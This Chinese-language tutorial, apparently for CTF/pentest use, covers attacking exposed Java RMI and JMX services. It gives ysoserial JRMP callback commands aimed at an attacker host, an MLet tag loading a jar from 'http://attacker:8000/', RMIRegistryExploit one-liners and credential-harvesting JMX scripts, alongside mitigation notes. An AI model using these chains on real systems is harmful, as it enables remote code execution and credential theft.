---
title: 裸 RMI 与 JMX 远程攻击面
categories: ["web"]
topics:
  - RMI registry（1099）与 stub 回连地址
  - JRMP 三步回连链与 ObjID 校验缺失
  - JMX RMI connector 无认证直连
  - MLet MBean 远程 jar 加载
  - jmx-rmi stub 与 MarshalledObject 反序列化
signals:
  - 1099/9010/9999 端口对 `JRMI` 握手有非空响应，或 `rmi-dumpregistry` 能列对象
  - 抛错栈出现 `java.rmi.UnmarshalException`、`StreamRemoteCall.executeCall`
  - JMX 探测能枚举 `java.lang:type=Runtime`、`Catalina:type=Server`
  - 进程命令行含 `-Dcom.sun.management.jmxremote.port=` 或 `authenticate=false`
load_when: 目标暴露 RMI 注册表、裸导出对象或 JMX 连接器（1099/9010/9999、Dubbo/WebLogic 的 RMI 面）时先读本文；只开 HTTP 端点的 JMX 桥（jolokia、JMXInvoker）走 web-jolokia-mbean.md 与 web-jboss-jmxinvoker.md，JNDI 注入模式见 web-jndi-injection-deep.md。
---

> **适用版本**：JDK 8–21 的 RMI/JMX 运行时；JMX agent 属性以 JDK 8 文档为准（9+ 一致）；ysoserial 0.0.6
> **最后更新**：2026-12-06
> **覆盖**：registry 枚举、JRMP 回连链、StreamRemoteCall/ObjID、JMX 认证属性与默认值、MLet/`MLetContent` 远程加载、stub 反序列化
> **参考**：Oracle JMX 监控管理指南、`javax.management.loading.MLet` javadoc、JEP 290、ysoserial、nmap NSEDoc，共 8 条

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

RMI 家族有三个不同的攻击面，先分清打的是哪一个：

| 端点 | 识别特征 | 典型端口 |
| --- | --- | --- |
| RMI registry | 能 `list` 出绑定名；`lookup` 后得到 `UnicastRef` stub | 1099（也可任意 `-p`） |
| JMX RMI connector | registry 里有固定名 `jmxrmi`；`jmxterm`/`jconsole` 能 `open` | registry 端口 + 导出端口 |
| 裸导出对象 | 无 registry，只有 export 端口；需直接发 RMI 调用 | 随机、9010、9999 |

快速判断顺序：

- **能不能连上并拿到 stub**：`nmap -p1099 --script rmi-dumpregistry <ip>`。输出里会打印绑定名、stub 的类名（`com.sun.jmx.remote.internal.PUnicastRef`、`RMIServerImpl_Stub`）和内嵌的 codebase，这是判断"是 JMX 还是普通服务"的最快证据。
- **连得上但调用超时**：stub 里写的是服务端自己看到的地址（`java.rmi.server.hostname`），NAT/容器里常是内网 IP，属于"能枚举但不能用"。
- **端口是 1099 但只有 HTTP 响应**：那是 HTTP 层的 JMX/序列化桥（jolokia、`/invoker/JMXInvokerServlet`），不要往 RMI 协议上硬套。
- **拿到 `jmxrmi` 就优先走 JMX**：JMX 链不需要目标有可利用 gadget，`createMBean` + `MLet` 是"原语级"利用，先跑一次 `nmap -sV --script rmi-dumpregistry` 再决定往哪个方向深挖。

## 核心知识点

### RMI 运行时骨架

- `rmiregistry` 默认监听 1099（`rmiregistry 1099` / `LocateRegistry.createRegistry(1099)`），它是**名字服务**：`bind`/`rebind`/`lookup`/`list`。
- 服务端把对象导出后，stub 里嵌入 `host:port` + `ObjID`；`java.rmi.server.hostname` 决定这个 host 取什么值。未设置时取本机第一块网卡地址，容器/NAT 环境经常不可达。
- 导出端口默认随机（`UnicastRemoteObject.exportObject`），所以"只有一个端口"的服务要么用了固定端口，要么 DGC 端口被复用。
- DGC（分布式 GC）是每个 VM 都有的隐藏远端接口：客户端租约由 `java.rmi.dgc.leaseValue` 控制（默认 600000 ms），`DGCImpl.dirty`/`clean` 是**任何能连导出端口的匿名客户端都能调用**的方法，也因此是反序列化 sink。
- 线上协议三种：StreamProtocol（0x4b，常用）、SingleOpProtocol（0x4c）、MultiplexProtocol（0x4d）。握手是 `JRMI` + 版本 `00 02` + 协议字节。

### 反序列化：`StreamRemoteCall` 与 ObjID

- 服务端收到调用后，`StreamRemoteCall.executeCall` 按流里的 `ObjID` 找目标对象并执行；**它不校验该 ObjID 是否由本 VM 导出**，也不校验调用方身份。于是任何能连到导出端口的客户端都能驱动一次"合法"调用，并让服务端对我们返回的对象执行 `readObject()`。
- 同理，`UnicastRef` 参数会在服务端被反序列化，`DGCImpl.dirty` 的 `Lease`/`VMID` 字段也是攻击面。要打这条链不需要 registry（registry 只负责发 stub）。
- 缓解：JDK 8u121 起 RMI registry 内置 `ObjectInputFilter`（`sun.rmi.registry.registryFilter` 可覆盖），后续版本把默认过滤扩展到 DGC 侧（`jdk.serialFilter` 全局生效）。具体版本边界与默认白名单**需实测**，判断方法见易错点表。
- `java.rmi.server.useCodebaseOnly` 自 7u21/6u45 起默认 `true`，远程 codebase 加载被禁；但**本地**本可以塞的 codebase（`-Djava.rmi.server.codebase`）仍能让服务端去拉类。

### JRMP 三步回连链

当目标端类路径干净（没有 CC/CB gadget）、但确实存在反序列化点时，用 JRMP 把"读什么"的决定权挪到自己机器上：

1. 攻击机起 JRMP server，声明"连接上来的人会收到这个 gadget 对象"；
2. 把 `JRMPClient` payload（内容是攻击机地址）送进目标的反序列化点；
3. 目标反序列化 `JRMPClient` → 主动连回攻击机 → 读到我们构造的对象 → **二次反序列化** → 触发。

```bash
# 1) 起 JRMP listener（回连后下发的 gadget 在这里指定）
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections6 'touch /tmp/pwn'
# 2) 生成指向攻击机的 payload
java -jar ysoserial.jar JRMPClient '<attacker>:1099' > /tmp/jrmp.ser
# 3) 送进反序列化点（registry bind/lookup 参数、DGC、Dubbo/HTTP 桥等）
```

一条命令版（适合 registry 允许 bind 的场景）：`java -cp ysoserial.jar ysoserial.exploit.RMIRegistryExploit <target> 1099 CommonsCollections6 'id'`。它内部自己起 listener，所以目标必须能反向连到你的监听端口。

### JMX 远程 connector 与默认安全属性

`com.sun.management.jmxremote.port=<port>` 会在该端口用固定名 **`jmxrmi`** 发布一个**私有、只读**的 RMI registry（不能 bind/rebind，只能 lookup），同时在随机端口导出 `RMIServer`/`RMIConnection` 对象。

| 系统属性 | 默认 | 关掉之后 |
| --- | --- | --- |
| `com.sun.management.jmxremote` | `true` | 连本地 Attach connector 都没了；该 connector **不检查 password/access 文件** |
| `com.sun.management.jmxremote.authenticate` | `true` | `false` 时忽略 password/access 文件，**所有用户拥有全部权限** |
| `com.sun.management.jmxremote.ssl` | `true` | `false` 即明文 RMI |
| `com.sun.management.jmxremote.registry.ssl` | `false` | 默认 registry 就是明文，stub 可被中间人替换 |
| `com.sun.management.jmxremote.ssl.need.client.auth` | `false` | 默认不做客户端证书校验 |

两者同关（`authenticate=false` + `ssl=false`）即"无任何校验"，官方原文的后果写得很直接：

> A remote client could create a `javax.management.loading.MLet` MBean and use it to create new MBeans from arbitrary URLs, at least if there is no security manager. In other words, a rogue remote client could make your Java application execute arbitrary code.

连接形态两种，注意**双端口**：

```bash
service:jmx:rmi:///jndi/rmi://10.0.0.5:9999/jmxrmi              # 单端口：导出对象与 registry 同端口
service:jmx:rmi://10.0.0.5:45435/jndi/rmi://10.0.0.5:1099/jmxrmi  # 双端口：导出端口 / registry
```

`authenticate=false` 时 `JMXConnectorFactory.connect(url)` 不带凭据即是**满权限** `MBeanServerConnection`：`createMBean`、`invoke`、`setAttribute`、`queryNames` 全可用。第一步通常不是 RCE，而是把 `java.lang:type=Runtime` 的 `SystemProperties`、`com.sun.management:type=DiagnosticCommand` 的 `vmCommandLine`/`vmSystemProperties` 读出来——启动参数里常有数据库口令、内网地址、JWT secret。

### MLet：远程 jar 加载

`javax.management.loading.MLet extends URLClassLoader`，官方描述就是"从远程 URL 实例化并注册 MBeans"。`getMBeansFromURL(url)` 会去取一个 MLET 文本文件，按标签里的 `CODE`/`ARCHIVE`/`CODEBASE` 从远处 jar 里加载类并注册为 MBean —— 类加载 = 构造函数执行 = 代码执行。

```xml
<MLET CODE="Exploit" ARCHIVE="exploit.jar" CODEBASE="http://attacker:8000/">
  <ARG TYPE="java.lang.String" VALUE="cmd">
</MLET>
```

- 前提：MLet 必须**已注册在 MBeanServer 上**，否则 `getMBeansFromURL` 抛 `IllegalStateException`；未给名字时默认注册为 `<defaultDomain>:type=MLet`。
- `MLetContent` 是 MLET 标签的解析结果；`MLet.check(version, codebase, jarfile, mlet)` 是唯一的可覆写校验钩子，默认实现原样返回 codebase（即不校验）。
- 目标有 SecurityManager 时，`MBeanTrustPermission("register")`/`MBeanPermission` 会拦下注册与加载；现代容器通常没有 SM，所以这条路在 CTF 里命中率很高。
- 现成工具：`mjet`、`remote-method-guesser`（`rmg`）都能把"注册 MLet → 指 jar → 触发加载"打包成一条命令；参数名与 JDK 版本相关，**需实测**。

### jmx-rmi stub 与 `MarshalledObject`

- **客户端侧**：客户端从 registry 取 `RMIServer` stub 时会反序列化它。谁能抢先占用 registry 端口（或 MITM 明文 registry），谁就能返回自己构造的序列化 stub → 客户端反序列化 → 客户端被 RCE。官方文档提到的是"偷密码"，同一机制换成 gadget 就是 RCE。
- **服务端侧**：`RMIServer.newClient(Object credentials)` 的 `credentials` 是**反序列化后**才交给认证器的；即使 `authenticate=false`，多数实现仍会先完成反序列化再忽略内容。把 ysoserial payload 包成 `MarshalledObject` 送进去是常见打法，是否成立取决于实现与过滤器，**需实测**。
- `MarshalledObject` 是"延迟反序列化"的包装器，JMX 内部用它传 RMIServer/RMIConnection。任何能让目标对你的字节调 `MarshalledObject.get()` 的路径都等于再开一个反序列化入口。
- JEP 290（`jdk.serialFilter`）是唯一靠谱的防线；`-Djdk.serialFilter=!org.apache.commons.*;*` 之类配置能把这些链一起掐掉。

### 与 HTTP JMX 桥的边界

| 入口 | 协议 | 反序列化点 | 去读 |
| --- | --- | --- | --- |
| jolokia `/jolokia/exec/...` | HTTP JSON | `exec` 的 MBean 参数 | web-jolokia-mbean.md |
| JBoss `/invoker/JMXInvokerServlet` | HTTP 序列化 | HTTP body 直接 `readObject` | web-jboss-jmxinvoker.md |
| 裸 JMX RMI | RMI | `newClient` credentials / stub | 本文 |

## 攻击链与解题流程

### Step 1 端口与服务识别

**目的**：确认是 RMI registry、JMX connector 还是普通 HTTP 桥。

**命令**：

```bash
nmap -sV -p1099,1098,9010,9011,9999,4444 --script rmi-dumpregistry <ip>
# 手工握手：发 JRMI + 版本 2 + StreamProtocol
printf 'JRMI\x00\x02\x4b' | timeout 3 nc -w 2 <ip> 1099 | xxd | head -3
```

**失败分支**：

- 端口开但握手无响应 → 多半是 HTTP/其他协议，回头抓 banner。
- 握手有响应但 `rmi-dumpregistry` 报错 → registry 有过滤或需要 TLS，先记下来换 JMX 直连。

### Step 2 枚举绑定与解析 stub

**目的**：拿到绑定名与 stub 内嵌地址，判断可达性。

**命令**：

```bash
nmap -p1099 --script rmi-dumpregistry <ip> -oN rmi.txt
# rmg 会自己完成 enum → 解析 stub → 打印可用方法
rmg enum <ip> 1099
```

**失败分支**：

- 只列出 `jmxrmi` → 转 Step 3。
- stub 里的地址是 `172.x`/`10.x` 内网 → 在目标侧做端口转发，或直接用导出端口重试（双端口形态）。
- `list` 返回空 → registry 存在但没有绑定，`bind` 可能被打（只读私有 registry 除外）。

### Step 3 JMX 无认证直连

**目的**：确认 `authenticate`/`ssl` 是否关闭，并把敏感属性读出来。

**命令**：

```bash
URL="service:jmx:rmi:///jndi/rmi://<ip>:<port>/jmxrmi"
java -jar jmxterm.jar -l "$URL" -v silent <<'EOF'
beans java.lang
bean java.lang:type=Runtime
get SystemProperties
bean com.sun.management:type=DiagnosticCommand
run vmCommandLine
EOF
```

**失败分支**：

- `FailedLoginException` → 认证开着，试 `monitorRole`/`controlRole` 弱口令（见 jmxremote.password）。
- `RMIConnectionException: connection timed out` → 双端口，换导出端口再试。
- `javax.naming.CommunicationException` → registry 不可达或名字不是 `jmxrmi`。

### Step 4 MLet 落地执行

**目的**：把远程 jar 变成目标进程里的类加载。

**命令**：

```bash
# 起 HTTP 服务放 exploit.jar 与 exploit.mlet（工具会代劳）
python3 mjet.py <ip> <jmx-port> exploit
# 或手工：createMBean(MLet) → invoke getMBeansFromURL(http://attacker/exploit.mlet)
```

**失败分支**：

- `IllegalStateException: The MLet MBean is not registered` → 先 `createMBean("javax.management.loading.MLet", "DefaultDomain:type=MLet")`。
- `ServiceNotFoundException` → mlet 文件里没有合法 MLET 标签或 `ARCHIVE` 缺失。
- `ClassNotFoundException` → CODEBASE 不可达，或目标出不了网；改成"上传 jar 到目标文件系统 + `file:` codebase"。

### Step 5 JRMP 回连（只有反序列化 sink 时）

**目的**：在目标无可用 gadget 但存在 `readObject` 点时把 gadget 决定权拿到手。

**命令**：

```bash
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections6 'id > /tmp/p'
java -jar ysoserial.jar JRMPClient '<attacker>:1099' > p.ser
# 把 p.ser 送进 sink：registry bind、DGC.dirty、Dubbo/HTTP 反序列化端点
```

**失败分支**：

- listener 一直没收到连接 → payload 没被反序列化（sink 不是 RMI 语义），换 sink。
- 目标连回但报 `ClassNotFoundException` → gadget 依赖的库不在目标 classpath，改 `CommonsBeanutils1`/`Spring1` 等。
- 目标侧 `jdk.serialFilter` 拒绝 → 换原生 gadget（`UnicastRef` 系）或干脆走 MLet。

### Step 6 巩固与验证

**目的**：确认命令真的执行、留下可复现的最小证据。

**命令**：

```bash
# 用 DiagnosticCommand 做无 gadget 验证
java -jar jmxterm.jar -l "$URL" -v silent <<'EOF'
bean com.sun.management:type=DiagnosticCommand
run gcClassHistogram -all
EOF
```

**失败分支**：

- 命令无回显 → 走外带（DNS/HTTP 回调）验证，别死等回显。
- `SecurityException` → access 文件只给了 `readonly`，转读敏感属性而非执行。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| stub 指向内网 IP | `java.rmi.server.hostname` 未设，目标在 NAT/容器里 | 能 `list` 不能调；用导出端口或目标侧转发绕过 |
| 只开导出端口无 registry | 服务端只管导出、registry 在别处或不用 | 直接向往生端口发 RMI 请求，靠 `ObjID` 猜/复用 |
| 私有只读 registry | JMX agent 默认行为 | 不能 `bind` 打注册表，但 `lookup` + 参数反序列化仍可打 |
| registry 触发过滤器 | JDK 8u121+ 默认 `registryFilter` | 报 `filter status: REJECTED`；改打 DGC 或导出端口 |
| 认证开着但口令弱 | 默认 `jmxremote.password` 里 `monitorRole`/`controlRole` | 常被改成 `admin`/空密码；只读角色也能读全部属性 |
| SSL 开着 | `jmxremote.ssl=true` | 需要 `SslRMIClientSocketFactory`；`registry.ssl=true` 要先拿服务端证书 |
| 只绑 127.0.0.1 | `-Dcom.sun.management.jmxremote.local.only=true` | 走 SSRF/端口转发，别指望直连 |
| SecurityManager 拦 MLet | 老容器开了 SM | `MBeanTrustPermission` 拒绝注册；改打 `DiagnosticCommand`/`RMIConnector` |

## 工具与脚本模板

**依赖与版本**

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| nmap + `rmi-dumpregistry` | 7.9x | registry 枚举、stub 解析 |
| jmxterm | 1.0.x（Java 8+） | JMX 交互、批处理 |
| mjet / remote-method-guesser | mjet 0.9、rmg 5.x | MLet 远程加载、RMI 全流程 |
| ysoserial | 0.0.6 | JRMP listener/client、gadget |
| jconsole / jcmd | 随 JDK | 连通性验证、无 gadget 命令执行 |

**脚本 1：RMI 握手矩阵（bash）**

```bash
#!/usr/bin/env bash
T=${1:?target}
for p in 1099 1098 9010 9011 9999 4444; do
  out=$(printf 'JRMI\x00\x02\x4b' | timeout 3 nc -w 2 "$T" "$p" 2>/dev/null | xxd -p | head -c 32)
  [ -n "$out" ] && echo "[+] $p rmi-like: $out"
done
```

**脚本 2：JMX 只读侦察（jmxterm 批处理）**

```bash
#!/usr/bin/env bash
U="service:jmx:rmi:///jndi/rmi://$1:$2/jmxrmi"   # 用法：./jmxrecon.sh <host> <registry-port>
cat > /tmp/jmx.jmx <<'EOF'
beans
bean java.lang:type=Runtime
get SystemProperties
bean com.sun.management:type=DiagnosticCommand
run vmCommandLine
run vmSystemProperties
EOF
java -jar jmxterm.jar -l "$U" -v silent < /tmp/jmx.jmx 2>&1 | tee jmx-recon.txt
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把"能 list"当成"能打" | 枚举出绑定但调用一直超时 | 看 stub 里的 host:port 是否可达，`nc -vz` 验一次 |
| 只试 1099 | 文档说 JMX 在 9999/9010，实际导出端口是随机的 | 抓 `nmap -p-` + 看 stub 端口；双端口形态两个都试 |
| registry 有过滤仍硬打 | `filter status: REJECTED` | 换 DGC/导出端口 sink，或换非 CC 依赖的原生 gadget |
| MLet 未注册就调 | `IllegalStateException` | 先 `createMBean`，确认 `queryNames` 里能看到 `type=MLet` |
| CODEBASE 不可达 | `ClassNotFoundException` 但 mlet 文件已读到 | 在目标视角能访问的地址上起 HTTP（不是你的 127.0.0.1） |
| 以为 codebase 能远程加载类 | 目标拒绝并报 `ClassNotFound` | JDK 7u21+ `useCodebaseOnly=true`，改 MLet/上传 jar |
| 用 MLet 打有 SM 的目标 | `MBeanTrustPermission`/`SecurityException` | 先 `getAttribute` 侦察再决定；改 `DiagnosticCommand` |
| 只按端口猜 JMX 配置 | 连上却报 `SecurityException`，或属性名对不上 | 读 `$JRE_HOME/lib/management/management.properties` 与进程启动参数，确认 `authenticate`/`ssl` 实际值 |

## 进阶方向

- **DGC 作为独立 sink**：`DGCImpl.dirty` 的 `Lease`/`VMID` 字段是所有导出对象的默认入口，适合做"没有业务 RMI 接口也能打"的通用面，配合 `jdk.serialFilter` 白名单做实战验证。
- **过滤器考古**：`sun.rmi.registry.registryFilter`、`jdk.serialFilter`、容器自带的 `ObjectInputFilter` 三层叠加时的优先级与绕过，需要按 JDK 小版本逐个实测。
- **客户端侧反序列化**：伪造 registry/中间人投递恶意 stub 打**客户端**（运维工具、监控探针），从"打服务器"扩展成"打管理面"。
- **JMX 属性 → 凭据链**：`DiagnosticCommand.vmSystemProperties`、Spring Boot 的 `JMX MBean` 暴露的 `spring.datasource.*` 是内网横向的高价值入口；先把这两条侦察路径做成固定检查项，再谈自动化。

## 参考来源

- [Monitoring and Management Using JMX Technology（JMX agent 属性与默认值）](https://docs.oracle.com/javase/8/docs/technotes/guides/management/agent.html)（访问于 2026-12-06）
- [javax.management.loading.MLet（MLET 标签语法与 getMBeansFromURL）](https://docs.oracle.com/javase/8/docs/api/javax/management/loading/MLet.html)（访问于 2026-12-06）
- [javax.management.loading.MLetContent](https://docs.oracle.com/javase/8/docs/api/javax/management/loading/MLetContent.html)（访问于 2026-12-06）
- [JEP 290: Filter Incoming Serialization Data](https://openjdk.org/jeps/290)（访问于 2026-12-06）
- [ysoserial（JRMPListener / JRMPClient / RMIRegistryExploit）](https://github.com/frohoff/ysoserial)（访问于 2026-12-06）
- [nmap NSEDoc: rmi-dumpregistry](https://nmap.org/nsedoc/scripts/rmi-dumpregistry.html)（访问于 2026-12-06）
- [remote-method-guesser（RMI 枚举与攻击工具）](https://github.com/qtc-de/remote-method-guesser)（访问于 2026-12-06）
- [mjet（JMX MLet 利用工具）](https://github.com/mogwailabs/mjet)（访问于 2026-12-06）
